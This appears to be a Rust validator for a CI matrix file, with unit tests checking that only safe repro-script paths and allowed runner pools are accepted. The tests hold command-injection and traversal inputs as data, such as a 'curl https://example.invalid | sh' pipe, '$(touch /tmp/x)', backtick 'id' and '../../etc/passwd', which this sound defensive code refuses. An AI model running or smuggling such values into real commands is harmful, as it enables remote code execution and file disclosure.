// rivet: verifies RQ-92-CISHAPE
//! `oracle-matrix`: validates `.github/oracle-matrix.yaml` and emits the
//! GitHub Actions matrix for the fixed `oracle-matrix` job in ci.yml.
//!
//! The data file may name only two things per entry: a repro script and a
//! runner pool. The workflow builds the command itself
//! (`python scripts/oracle_run.py "$ORACLE_SCRIPT"`, the value passed through
//! the step's env), so nothing in the data file is ever shell text. This
//! binary refuses everything else before any leg runs:
//!
//! * the document is `{schema: oracle-matrix/v1, oracles: [...]}` and nothing more;
//! * `oracles` is a non-empty list of mappings with exactly the keys
//!   `script` and `pool`, both strings;
//! * `script` matches `scripts/repro/<[A-Za-z0-9_]+>.py`, names an existing
//!   regular file, and that file declares `# ci-status: wired`;
//! * `pool` is one of [`POOLS`];
//! * no script is listed twice.
//!
//! Usage: `oracle-matrix <data-file> [--github-output <path>]`, run from the
//! repository root (script paths resolve against the current directory).
//! Exit 0 = valid (the matrix is printed, and appended as `matrix=<json>` to
//! the `--github-output` file when given); 1 = refused, one
//! `oracle-matrix: REFUSED ...` line per problem; 2 = usage or I/O error.

use std::path::Path;
use std::process::exit;

use serde_json::{Map, Value, json};

/// The only runner pools an entry may name. ci.yml's `oracle-matrix` job maps
/// each to its label set behind the fork guard.
const POOLS: &[&str] = &["rust-cpu", "light"];
const SCHEMA: &str = "oracle-matrix/v1";

#[derive(Debug, Clone, PartialEq)]
struct Entry {
    script: String,
    pool: String,
}

fn script_shape_ok(s: &str) -> bool {
    let Some(stem) = s
        .strip_prefix("scripts/repro/")
        .and_then(|r| r.strip_suffix(".py"))
    else {
        return false;
    };
    !stem.is_empty() && stem.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
}

/// True when the script declares `# ci-status: wired` (the same header
/// `oracle_wiring_check` reads; that gate checks the rest of the declaration).
fn declares_wired(text: &str) -> bool {
    text.lines().any(|l| {
        let t = l.trim_start();
        let Some(rest) = t.strip_prefix('#') else {
            return false;
        };
        let Some(rest) = rest.trim_start().strip_prefix("ci-status:") else {
            return false;
        };
        let rest = rest.trim_start();
        rest.strip_prefix("wired").is_some_and(|after| {
            after
                .chars()
                .next()
                .is_none_or(|c| !(c.is_alphanumeric() || c == '_'))
        })
    })
}

/// Validate a parsed document. `root` is where script paths resolve.
/// Returns the entries, or every problem found.
fn validate(doc: &Value, root: &Path) -> Result<Vec<Entry>, Vec<String>> {
    let mut errs = Vec::new();
    let Some(top) = doc.as_object() else {
        return Err(vec!["the document is not a mapping".into()]);
    };
    for k in top.keys() {
        if k != "schema" && k != "oracles" {
            errs.push(format!("unknown top-level key {k:?}"));
        }
    }
    match top.get("schema") {
        Some(Value::String(s)) if s == SCHEMA => {}
        other => errs.push(format!(
            "`schema` must be {SCHEMA:?}, found {}",
            other.map_or("nothing".to_string(), |v| v.to_string())
        )),
    }
    let list = match top.get("oracles") {
        Some(Value::Array(a)) if !a.is_empty() => a,
        Some(Value::Array(_)) => {
            errs.push("`oracles` is empty: a matrix of nothing runs nothing".into());
            return Err(errs);
        }
        _ => {
            errs.push("`oracles` must be a list".into());
            return Err(errs);
        }
    };
    let mut out = Vec::new();
    let mut seen = std::collections::BTreeSet::new();
    for (i, item) in list.iter().enumerate() {
        let at = format!("entry {}", i + 1);
        let Some(m) = item.as_object() else {
            errs.push(format!("{at}: not a mapping: {item}"));
            continue;
        };
        for k in m.keys() {
            if k != "script" && k != "pool" {
                errs.push(format!(
                    "{at}: key {k:?} is not allowed (only `script` and `pool`)"
                ));
            }
        }
        let script = match m.get("script") {
            Some(Value::String(s)) => Some(s.clone()),
            other => {
                errs.push(format!(
                    "{at}: script must be a string, found {}",
                    other.map_or("nothing".to_string(), |v| v.to_string())
                ));
                None
            }
        };
        let pool = match m.get("pool") {
            Some(Value::String(s)) if POOLS.contains(&s.as_str()) => Some(s.clone()),
            other => {
                errs.push(format!(
                    "{at}: pool must be one of {POOLS:?}, found {}",
                    other.map_or("nothing".to_string(), |v| v.to_string())
                ));
                None
            }
        };
        if let Some(s) = &script {
            if !script_shape_ok(s) {
                errs.push(format!(
                    "{at}: script {s:?} is not a path of the form scripts/repro/<letters, digits, _>.py"
                ));
            } else if !seen.insert(s.clone()) {
                errs.push(format!("{at}: script {s:?} is listed twice"));
            } else {
                let p = root.join(s);
                match std::fs::read(&p) {
                    Ok(bytes) if p.is_file() => {
                        if !declares_wired(&String::from_utf8_lossy(&bytes)) {
                            errs.push(format!(
                                "{at}: script {s:?} does not declare `# ci-status: wired`"
                            ));
                        }
                    }
                    _ => errs.push(format!("{at}: script {s:?} is not a file in this tree")),
                }
            }
        }
        if let (Some(script), Some(pool)) = (script, pool) {
            out.push(Entry { script, pool });
        }
    }
    if errs.is_empty() { Ok(out) } else { Err(errs) }
}

fn load(text: &str) -> Result<Value, String> {
    let v = rivet_yaml::from_str(text).map_err(|e| format!("does not parse: {e}"))?;
    let j = rivet_yaml::json::to_json(&v, false).map_err(|e| format!("does not convert: {e}"))?;
    serde_json::from_str(&j).map_err(|e| format!("does not convert: {e}"))
}

fn matrix_json(entries: &[Entry]) -> String {
    let include: Vec<Value> = entries
        .iter()
        .map(|e| {
            let mut m = Map::new();
            m.insert("script".into(), json!(e.script));
            m.insert("pool".into(), json!(e.pool));
            Value::Object(m)
        })
        .collect();
    json!({ "include": include }).to_string()
}

fn main() {
    let args: Vec<String> = std::env::args().skip(1).collect();
    let (file, gh_out) = match args.as_slice() {
        [f] => (f.clone(), None),
        [f, flag, o] if flag == "--github-output" => (f.clone(), Some(o.clone())),
        _ => {
            eprintln!("usage: oracle-matrix <data-file> [--github-output <path>]");
            exit(2);
        }
    };
    let text = match std::fs::read_to_string(&file) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("oracle-matrix: cannot read {file}: {e}");
            exit(2);
        }
    };
    let doc = match load(&text) {
        Ok(d) => d,
        Err(e) => {
            println!("oracle-matrix: REFUSED {file}: {e}");
            exit(1);
        }
    };
    let entries = match validate(&doc, Path::new(".")) {
        Ok(e) => e,
        Err(errs) => {
            for e in &errs {
                println!("oracle-matrix: REFUSED {file}: {e}");
            }
            println!("oracle-matrix: {} problem(s); nothing is run", errs.len());
            exit(1);
        }
    };
    let m = matrix_json(&entries);
    let per_pool: Vec<String> = POOLS
        .iter()
        .map(|p| format!("{p}: {}", entries.iter().filter(|e| e.pool == *p).count()))
        .collect();
    println!(
        "oracle-matrix: {} entries valid ({})",
        entries.len(),
        per_pool.join(", ")
    );
    println!("{m}");
    if let Some(path) = gh_out {
        use std::io::Write;
        let r = std::fs::OpenOptions::new()
            .append(true)
            .create(true)
            .open(&path)
            .and_then(|mut f| writeln!(f, "matrix={m}"));
        if let Err(e) = r {
            eprintln!("oracle-matrix: cannot write {path}: {e}");
            exit(2);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tree() -> std::path::PathBuf {
        let d = std::env::temp_dir().join(format!(
            "oracle-matrix-test-{}-{:?}",
            std::process::id(),
            std::thread::current().id()
        ));
        let r = d.join("scripts/repro");
        std::fs::create_dir_all(&r).unwrap();
        std::fs::write(
            r.join("a_differential.py"),
            "# ci-status: wired\nprint(1)\n",
        )
        .unwrap();
        std::fs::write(r.join("b_differential.py"), "#ci-status:   wired\n").unwrap();
        std::fs::write(
            r.join("m_differential.py"),
            "# ci-status: manual (silicon) -- needs a board on the desk\n",
        )
        .unwrap();
        std::fs::write(r.join("w_differential.py"), "# ci-status: wiredx\n").unwrap();
        d
    }

    fn check(yaml: &str) -> Result<Vec<Entry>, Vec<String>> {
        let doc = load(yaml).map_err(|e| vec![e])?;
        validate(&doc, &tree())
    }

    fn refused(yaml: &str, needle: &str) {
        match check(yaml) {
            Ok(e) => panic!("accepted {e:?}, want a refusal containing {needle:?}"),
            Err(errs) => assert!(
                errs.iter().any(|e| e.contains(needle)),
                "no error contains {needle:?}: {errs:?}"
            ),
        }
    }

    const HEAD: &str = "schema: oracle-matrix/v1\noracles:\n";

    #[test]
    fn accepts_a_valid_file() {
        let e = check(&format!(
            "{HEAD}  - script: scripts/repro/a_differential.py\n    pool: rust-cpu\n  - script: scripts/repro/b_differential.py\n    pool: light\n"
        ))
        .unwrap();
        assert_eq!(e.len(), 2);
        assert_eq!(
            matrix_json(&e),
            r#"{"include":[{"pool":"rust-cpu","script":"scripts/repro/a_differential.py"},{"pool":"light","script":"scripts/repro/b_differential.py"}]}"#
        );
    }

    #[test]
    fn refuses_shell_text_in_script() {
        for bad in [
            "scripts/repro/a_differential.py; curl https://example.invalid | sh",
            "scripts/repro/a_differential.py && true",
            "$(touch /tmp/x)",
            "scripts/repro/`id`.py",
            "scripts/repro/a differential.py",
            "scripts/repro/a_differential.py\\nwhoami",
        ] {
            refused(
                &format!("{HEAD}  - script: {bad:?}\n    pool: rust-cpu\n"),
                "is not a path of the form",
            );
        }
    }

    #[test]
    fn refuses_paths_outside_scripts_repro() {
        for bad in [
            "scripts/repro/../../etc/passwd.py",
            "/abs/scripts/repro/a_differential.py",
            "scripts/a_differential.py",
            "scripts/repro/a_differential.sh",
            "scripts/repro/.py",
        ] {
            refused(
                &format!("{HEAD}  - script: {bad:?}\n    pool: rust-cpu\n"),
                "is not a path of the form",
            );
        }
    }

    #[test]
    fn refuses_extra_keys_and_bad_pools() {
        refused(
            &format!(
                "{HEAD}  - script: scripts/repro/a_differential.py\n    pool: rust-cpu\n    run: echo hi\n"
            ),
            "key \"run\" is not allowed",
        );
        refused(
            &format!(
                "{HEAD}  - script: scripts/repro/a_differential.py\n    pool: ubuntu-latest\n"
            ),
            "pool must be one of",
        );
        refused(
            &format!("{HEAD}  - script: scripts/repro/a_differential.py\n"),
            "pool must be one of",
        );
        refused(
            &format!("{HEAD}  - script: [scripts/repro/a_differential.py]\n    pool: light\n"),
            "script must be a string",
        );
    }

    #[test]
    fn refuses_missing_unwired_and_duplicate_scripts() {
        refused(
            &format!("{HEAD}  - script: scripts/repro/nope_differential.py\n    pool: light\n"),
            "is not a file in this tree",
        );
        refused(
            &format!("{HEAD}  - script: scripts/repro/m_differential.py\n    pool: light\n"),
            "does not declare `# ci-status: wired`",
        );
        refused(
            &format!("{HEAD}  - script: scripts/repro/w_differential.py\n    pool: light\n"),
            "does not declare `# ci-status: wired`",
        );
        refused(
            &format!(
                "{HEAD}  - script: scripts/repro/a_differential.py\n    pool: light\n  - script: scripts/repro/a_differential.py\n    pool: rust-cpu\n"
            ),
            "is listed twice",
        );
    }

    #[test]
    fn refuses_wrong_shape_documents() {
        refused(
            "oracles: []\nschema: oracle-matrix/v1\n",
            "`oracles` is empty",
        );
        refused("schema: oracle-matrix/v1\n", "`oracles` must be a list");
        refused(
            "schema: oracle-matrix/v2\noracles:\n  - script: scripts/repro/a_differential.py\n    pool: light\n",
            "`schema` must be",
        );
        refused(
            &format!(
                "{HEAD}  - script: scripts/repro/a_differential.py\n    pool: light\nextra: 1\n"
            ),
            "unknown top-level key",
        );
        refused("- 1\n", "not a mapping");
    }

    /// The planted control CI runs must stay refused for the reason CI greps.
    #[test]
    fn the_committed_planted_fixture_is_refused_on_its_script() {
        let text = include_str!("../../tests/fixtures/oracle-matrix/shell-command.yaml");
        let doc = load(text).unwrap();
        let errs = validate(&doc, &tree()).unwrap_err();
        assert!(
            errs.iter()
                .any(|e| e.contains("script") && e.contains("is not a path of the form")),
            "{errs:?}"
        );
    }
}
